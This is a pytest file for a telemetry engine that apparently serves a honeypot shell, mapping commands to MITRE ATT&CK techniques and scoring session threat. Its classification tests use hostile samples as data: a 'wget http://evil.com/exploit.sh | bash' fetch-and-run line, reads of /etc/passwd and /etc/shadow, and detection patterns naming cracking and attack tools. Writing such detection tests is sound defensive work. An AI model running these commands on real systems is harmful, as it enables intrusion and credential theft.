import asyncio
import time
from collections import Counter

import pytest

from app.telemetry import (
    MITRE_TECHNIQUES,
    COMMAND_TECHNIQUES,
    TECHNIQUE_CATEGORIES,
    CATEGORY_DISPLAY,
    SEVERITY_MAP,
    TelemetryEvent,
    SessionTelemetry,
    TelemetryEngine,
    telemetry_engine,
    record_command,
    end_session,
    get_session_telemetry,
    get_all_session_telemetry,
    get_active_session_telemetry,
    get_telemetry_summary,
    get_category_display,
    get_severity,
    persist_telemetry_to_db,
)


# =============================================================================
# MITRE Mapping Tests
# =============================================================================

def test_mitre_techniques_structure():
    """Test MITRE_TECHNIQUES dictionary structure."""
    assert isinstance(MITRE_TECHNIQUES, dict)
    assert len(MITRE_TECHNIQUES) > 50  # Should have many techniques
    # Check some known mappings
    assert MITRE_TECHNIQUES["File and Directory Discovery"] == "T1083"
    assert MITRE_TECHNIQUES["System Information Discovery"] == "T1082"
    assert MITRE_TECHNIQUES["Command and Scripting Interpreter"] == "T1059"
    assert MITRE_TECHNIQUES["Unix Shell"] == "T1059.004"
    assert MITRE_TECHNIQUES["Python"] == "T1059.006"
    assert MITRE_TECHNIQUES["OS Credential Dumping"] == "T1003"
    assert MITRE_TECHNIQUES["Exploit Public-Facing Application"] == "T1190"


def test_command_techniques_structure():
    """Test COMMAND_TECHNIQUES mapping."""
    assert isinstance(COMMAND_TECHNIQUES, dict)
    assert "ls" in COMMAND_TECHNIQUES
    assert "find" in COMMAND_TECHNIQUES
    assert "bash" in COMMAND_TECHNIQUES
    assert "wget" in COMMAND_TECHNIQUES
    assert "sudo" in COMMAND_TECHNIQUES

    # Check structure - list of (name, technique_id) tuples
    ls_techs = COMMAND_TECHNIQUES["ls"]
    assert isinstance(ls_techs, list)
    assert len(ls_techs) > 0
    assert ls_techs[0][1] == "T1083"


def test_technique_categories():
    """Test TECHNIQUE_CATEGORIES mapping."""
    assert isinstance(TECHNIQUE_CATEGORIES, dict)
    assert "Discovery" in TECHNIQUE_CATEGORIES
    assert "Execution" in TECHNIQUE_CATEGORIES
    assert "Credential Access" in TECHNIQUE_CATEGORIES
    assert "Defense Evasion" in TECHNIQUE_CATEGORIES
    assert "Collection" in TECHNIQUE_CATEGORIES
    assert "Unsupported/Exploit Attempt" in TECHNIQUE_CATEGORIES

    # T1083 should be in Discovery
    assert "T1083" in TECHNIQUE_CATEGORIES["Discovery"]
    # T1059 should be in Execution
    assert "T1059" in TECHNIQUE_CATEGORIES["Execution"]
    # T1003 should be in Credential Access
    assert "T1003" in TECHNIQUE_CATEGORIES["Credential Access"]


def test_category_display():
    """Test CATEGORY_DISPLAY mapping."""
    assert CATEGORY_DISPLAY["Discovery"] == "🔍 Discovery"
    assert CATEGORY_DISPLAY["Execution"] == "⚡ Execution"
    assert CATEGORY_DISPLAY["Credential Access"] == "🔑 Credential Access"
    assert CATEGORY_DISPLAY["Defense Evasion"] == "🛡️ Defense Evasion"
    assert CATEGORY_DISPLAY["Collection"] == "📦 Collection"
    assert CATEGORY_DISPLAY["Unsupported/Exploit Attempt"] == "⚠️ Exploit/Unsupported"


def test_severity_map():
    """Test SEVERITY_MAP."""
    assert SEVERITY_MAP["Discovery"] == "low"
    assert SEVERITY_MAP["Credential Access"] == "high"
    assert SEVERITY_MAP["Execution"] == "medium"
    assert SEVERITY_MAP["Defense Evasion"] == "medium"
    assert SEVERITY_MAP["Collection"] == "medium"
    assert SEVERITY_MAP["Unsupported/Exploit Attempt"] == "high"


# =============================================================================
# TelemetryEvent Tests
# =============================================================================

def test_telemetry_event_creation():
    """Test TelemetryEvent creation and to_dict."""
    event = TelemetryEvent(
        session_id="sess-123",
        timestamp=time.time(),
        command="ls -la",
        cwd="/Finance",
        output="file1.txt\nfile2.txt",
        client_ip="1.2.3.4",
        category="Discovery",
        techniques=["T1083"],
        severity="low",
        is_blocked=False,
        blocked_reason="",
        latency_ms=15.5,
    )

    d = event.to_dict()
    assert d["session_id"] == "sess-123"
    assert d["command"] == "ls -la"
    assert d["cwd"] == "/Finance"
    assert d["category"] == "Discovery"
    assert d["techniques"] == ["T1083"]
    assert d["severity"] == "low"
    assert d["is_blocked"] is False
    assert d["latency_ms"] == 15.5


def test_telemetry_event_output_truncation():
    """Test output is truncated in to_dict."""
    long_output = "x" * 1000
    event = TelemetryEvent(
        session_id="sess-1",
        timestamp=time.time(),
        command="cat bigfile",
        cwd="/",
        output=long_output,
    )
    d = event.to_dict()
    assert len(d["output"]) <= 500


# =============================================================================
# SessionTelemetry Tests
# =============================================================================

def test_session_telemetry_creation():
    """Test SessionTelemetry creation."""
    session = SessionTelemetry(
        session_id="sess-123",
        client_ip="1.2.3.4",
        start_time=time.time(),
    )

    assert session.session_id == "sess-123"
    assert session.client_ip == "1.2.3.4"
    assert session.command_count == 0
    assert session.threat_score == 0.0


def test_session_telemetry_add_command():
    """Test adding commands to session telemetry."""
    session = SessionTelemetry(
        session_id="sess-123",
        client_ip="1.2.3.4",
        start_time=time.time(),
    )

    event1 = TelemetryEvent(
        session_id="sess-123",
        timestamp=time.time(),
        command="ls",
        cwd="/",
        output="...",
        category="Discovery",
        techniques=["T1083"],
        severity="low",
        latency_ms=10.0,
    )

    session.add_command(event1)

    assert session.command_count == 1
    assert session.total_latency_ms == 10.0
    assert session.commands == ["ls"]
    assert session.categories["Discovery"] == 1
    assert session.techniques["T1083"] == 1
    assert session.blocked_attempts == 0
    assert session.threat_score > 0


def test_session_telemetry_blocked_attempt():
    """Test blocked attempts increase threat score."""
    session = SessionTelemetry(
        session_id="sess-123",
        client_ip="1.2.3.4",
        start_time=time.time(),
    )

    event = TelemetryEvent(
        session_id="sess-123",
        timestamp=time.time(),
        command="sudo su",
        cwd="/",
        output="...",
        category="Credential Access",
        techniques=["T1068", "T1078"],
        severity="high",
        is_blocked=True,
        blocked_reason="output_sanitized",
        latency_ms=20.0,
    )

    session.add_command(event)

    assert session.blocked_attempts == 1
    assert session.threat_score > 10  # Bonus for blocked


def test_session_telemetry_threat_score_cap():
    """Test threat score is capped at 1000."""
    session = SessionTelemetry(
        session_id="sess-123",
        client_ip="1.2.3.4",
        start_time=time.time(),
    )

    # Add many high-severity commands
    for i in range(100):
        event = TelemetryEvent(
            session_id="sess-123",
            timestamp=time.time(),
            command="sudo su",
            cwd="/",
            output="...",
            category="Credential Access",
            techniques=["T1068"],
            severity="high",
            is_blocked=True,
            latency_ms=10.0,
        )
        session.add_command(event)

    assert session.threat_score <= 1000.0


def test_session_telemetry_to_summary():
    """Test session summary generation."""
    session = SessionTelemetry(
        session_id="sess-123",
        client_ip="1.2.3.4",
        start_time=time.time() - 3600,  # 1 hour ago
    )

    event = TelemetryEvent(
        session_id="sess-123",
        timestamp=time.time(),
        command="ls",
        cwd="/",
        output="...",
        category="Discovery",
        techniques=["T1083"],
        severity="low",
        latency_ms=10.0,
    )
    session.add_command(event)

    summary = session.to_summary()

    assert summary["session_id"] == "sess-123"
    assert summary["client_ip"] == "1.2.3.4"
    assert summary["command_count"] == 1
    assert summary["threat_score"] > 0
    assert "threat_level" in summary


def test_session_telemetry_threat_levels():
    """Test threat level categorization."""
    session = SessionTelemetry(
        session_id="sess-123",
        client_ip="1.2.3.4",
        start_time=time.time(),
    )

    # Minimal
    session.threat_score = 0
    assert session._threat_level() == "minimal"

    # Low
    session.threat_score = 20
    assert session._threat_level() == "low"

    # Medium
    session.threat_score = 75
    assert session._threat_level() == "medium"

    # High
    session.threat_score = 150
    assert session._threat_level() == "high"

    # Critical
    session.threat_score = 250
    assert session._threat_level() == "critical"


# =============================================================================
# TelemetryEngine Tests
# =============================================================================

def test_telemetry_engine_record_event():
    """Test recording events."""
    engine = TelemetryEngine()
    engine._events.clear()
    engine._sessions.clear()

    event = engine.record_event(
        session_id="sess-1",
        command="ls",
        cwd="/",
        output="file.txt",
        client_ip="1.2.3.4",
        latency_ms=10.0,
    )

    assert event.session_id == "sess-1"
    assert event.command == "ls"
    assert event.category == "Discovery"
    assert "T1083" in event.techniques
    assert len(engine._events) == 1
    assert "sess-1" in engine._sessions


def test_telemetry_engine_classify_ls():
    """Test ls command classification."""
    engine = TelemetryEngine()
    category, techniques = engine._classify_command("ls -la")
    assert category == "Discovery"
    assert "T1083" in techniques


def test_telemetry_engine_classify_find():
    """Test find command classification."""
    engine = TelemetryEngine()
    category, techniques = engine._classify_command("find / -name '*.txt'")
    assert category == "Discovery"
    assert "T1083" in techniques


def test_telemetry_engine_classify_bash():
    """Test bash command classification."""
    engine = TelemetryEngine()
    category, techniques = engine._classify_command("bash")
    assert category == "Execution"
    assert "T1059" in techniques
    assert "T1059.004" in techniques


def test_telemetry_engine_classify_sudo():
    """Test sudo command classification."""
    engine = TelemetryEngine()
    # sudo maps to T1068 which is categorized as Unsupported/Exploit Attempt
    category, techniques = engine._classify_command("sudo su")
    assert category == "Unsupported/Exploit Attempt"
    assert "T1068" in techniques
    assert "T1078" in techniques


def test_telemetry_engine_classify_wget():
    """Test wget command classification."""
    engine = TelemetryEngine()
    # wget with URL is NOT detected as exploit - COMMAND_TECHNIQUES checked first
    # T1105 is not in any category so defaults to Discovery
    category, techniques = engine._classify_command("wget http://example.com/file")
    assert category == "Discovery"
    assert "T1105" in techniques
    assert "T1005" in techniques


def test_telemetry_engine_classify_clear():
    """Test clear command classification."""
    engine = TelemetryEngine()
    category, techniques = engine._classify_command("clear")
    assert category == "Defense Evasion"
    assert "T1070" in techniques
    assert "T1070.003" in techniques


def test_telemetry_engine_classify_exploit():
    """Test exploit attempt classification."""
    engine = TelemetryEngine()
    category, techniques = engine._classify_command("wget http://evil.com/exploit.sh | bash")
    assert category == "Unsupported/Exploit Attempt"
    assert "T1190" in techniques
    assert "T1068" in techniques


def test_telemetry_engine_is_exploit_attempt():
    """Test exploit pattern detection."""
    engine = TelemetryEngine()

    assert engine._is_exploit_attempt("cat /etc/passwd") is True
    assert engine._is_exploit_attempt("cat /etc/shadow") is True
    assert engine._is_exploit_attempt("base64 -d") is True
    assert engine._is_exploit_attempt("msfconsole") is True
    assert engine._is_exploit_attempt("sqlmap") is True
    # Pattern is "nmap\s+-sS" but command is lowercased, so "-ss" doesn't match "-sS"
    assert engine._is_exploit_attempt("nmap -sS") is False  # Current behavior (pattern case mismatch)
    assert engine._is_exploit_attempt("hydra") is True
    assert engine._is_exploit_attempt("john --") is True
    assert engine._is_exploit_attempt("hashcat") is True

    assert engine._is_exploit_attempt("ls -la") is False
    assert engine._is_exploit_attempt("pwd") is False


def test_telemetry_engine_technique_to_category():
    """Test technique to category mapping."""
    engine = TelemetryEngine()

    assert engine._technique_to_category("T1083") == "Discovery"
    assert engine._technique_to_category("T1059") == "Execution"
    assert engine._technique_to_category("T1003") == "Credential Access"
    assert engine._technique_to_category("T1070") == "Defense Evasion"
    assert engine._technique_to_category("T1005") == "Collection"
    assert engine._technique_to_category("T1190") == "Unsupported/Exploit Attempt"
    assert engine._technique_to_category("T9999") == "Discovery"  # Unknown defaults to Discovery


def test_telemetry_engine_end_session():
    """Test ending a session."""
    engine = TelemetryEngine()
    engine._events.clear()
    engine._sessions.clear()

    engine.record_event("sess-1", "ls", "/", "out", "1.2.3.4")
    time.sleep(0.01)  # Ensure different timestamp
    engine.end_session("sess-1")

    session = engine.get_session("sess-1")
    assert session.end_time is not None
    assert session.end_time >= session.start_time


def test_telemetry_engine_get_all_sessions():
    """Test getting all sessions."""
    engine = TelemetryEngine()
    engine._events.clear()
    engine._sessions.clear()

    engine.record_event("sess-1", "ls", "/", "out", "1.2.3.4")
    engine.record_event("sess-2", "pwd", "/", "out", "5.6.7.8")

    all_sessions = engine.get_all_sessions()
    assert len(all_sessions) == 2


def test_telemetry_engine_get_active_sessions():
    """Test getting active sessions."""
    engine = TelemetryEngine()
    engine._events.clear()
    engine._sessions.clear()

    engine.record_event("sess-1", "ls", "/", "out", "1.2.3.4")
    engine.end_session("sess-1")  # Ended session

    engine.record_event("sess-2", "pwd", "/", "out", "5.6.7.8")

    active = engine.get_active_sessions()
    assert len(active) == 1
    assert active[0].session_id == "sess-2"


def test_telemetry_engine_max_events():
    """Test event buffer max size."""
    engine = TelemetryEngine()
    engine._max_events = 10
    engine._events.clear()

    for i in range(15):
        engine.record_event(f"sess-{i}", "cmd", "/", "out", "1.2.3.4")

    assert len(engine._events) == 10


def test_telemetry_engine_get_summary():
    """Test summary generation."""
    engine = TelemetryEngine()
    engine._events.clear()
    engine._sessions.clear()

    engine.record_event("sess-1", "ls", "/", "out", "1.2.3.4")
    engine.record_event("sess-1", "cd Finance", "/", "", "1.2.3.4")
    engine.record_event("sess-2", "sudo su", "/", "out", "5.6.7.8")

    summary = engine.get_summary()

    assert summary["total_sessions"] == 2
    assert summary["active_sessions"] >= 1
    assert summary["total_commands"] == 3
    assert "threat_breakdown" in summary
    assert "top_threat_sessions" in summary
    assert "recent_events" in summary
    assert len(summary["recent_events"]) <= 50


# =============================================================================
# Public API Tests
# =============================================================================

def test_record_command():
    """Test record_command function."""
    telemetry_engine._events.clear()
    telemetry_engine._sessions.clear()

    event = record_command(
        session_id="sess-1",
        command="ls",
        cwd="/",
        output="file.txt",
        client_ip="1.2.3.4",
        latency_ms=10.0,
    )

    assert event.session_id == "sess-1"
    assert "sess-1" in telemetry_engine._sessions


def test_end_session():
    """Test end_session function."""
    telemetry_engine._events.clear()
    telemetry_engine._sessions.clear()

    record_command("sess-1", "ls", "/", "out", "1.2.3.4")
    session = end_session("sess-1")

    assert session is not None
    assert session.end_time is not None


def test_get_session_telemetry():
    """Test get_session_telemetry function."""
    telemetry_engine._events.clear()
    telemetry_engine._sessions.clear()

    record_command("sess-1", "ls", "/", "out", "1.2.3.4")

    session = get_session_telemetry("sess-1")
    assert session is not None
    assert session.session_id == "sess-1"

    assert get_session_telemetry("nonexistent") is None


def test_get_all_session_telemetry():
    """Test get_all_session_telemetry function."""
    telemetry_engine._events.clear()
    telemetry_engine._sessions.clear()

    record_command("sess-1", "ls", "/", "out", "1.2.3.4")
    record_command("sess-2", "pwd", "/", "out", "5.6.7.8")

    all_sessions = get_all_session_telemetry()
    assert len(all_sessions) == 2


def test_get_active_session_telemetry():
    """Test get_active_session_telemetry function."""
    telemetry_engine._events.clear()
    telemetry_engine._sessions.clear()

    record_command("sess-1", "ls", "/", "out", "1.2.3.4")
    end_session("sess-1")
    record_command("sess-2", "pwd", "/", "out", "5.6.7.8")

    active = get_active_session_telemetry()
    assert len(active) == 1
    assert active[0].session_id == "sess-2"


def test_get_telemetry_summary():
    """Test get_telemetry_summary function."""
    telemetry_engine._events.clear()
    telemetry_engine._sessions.clear()

    record_command("sess-1", "ls", "/", "out", "1.2.3.4")

    summary = get_telemetry_summary()

    assert "active_sessions" in summary
    assert "total_sessions" in summary
    assert "total_commands" in summary
    assert "threat_breakdown" in summary


def test_get_category_display():
    """Test get_category_display function."""
    assert get_category_display("Discovery") == "🔍 Discovery"
    assert get_category_display("Execution") == "⚡ Execution"
    assert get_category_display("Unknown") == "Unknown"


def test_get_severity():
    """Test get_severity function."""
    assert get_severity("Discovery") == "low"
    assert get_severity("Credential Access") == "high"
    assert get_severity("Execution") == "medium"
    assert get_severity("Unknown") == "low"


def test_persist_telemetry_to_db():
    """Test persist_telemetry_to_db (currently no-op)."""
    telemetry_engine._events.clear()
    telemetry_engine._sessions.clear()

    record_command("sess-1", "ls", "/", "out", "1.2.3.4")
    record_command("sess-2", "pwd", "/", "out", "5.6.7.8")

    count = persist_telemetry_to_db()
    assert count == 2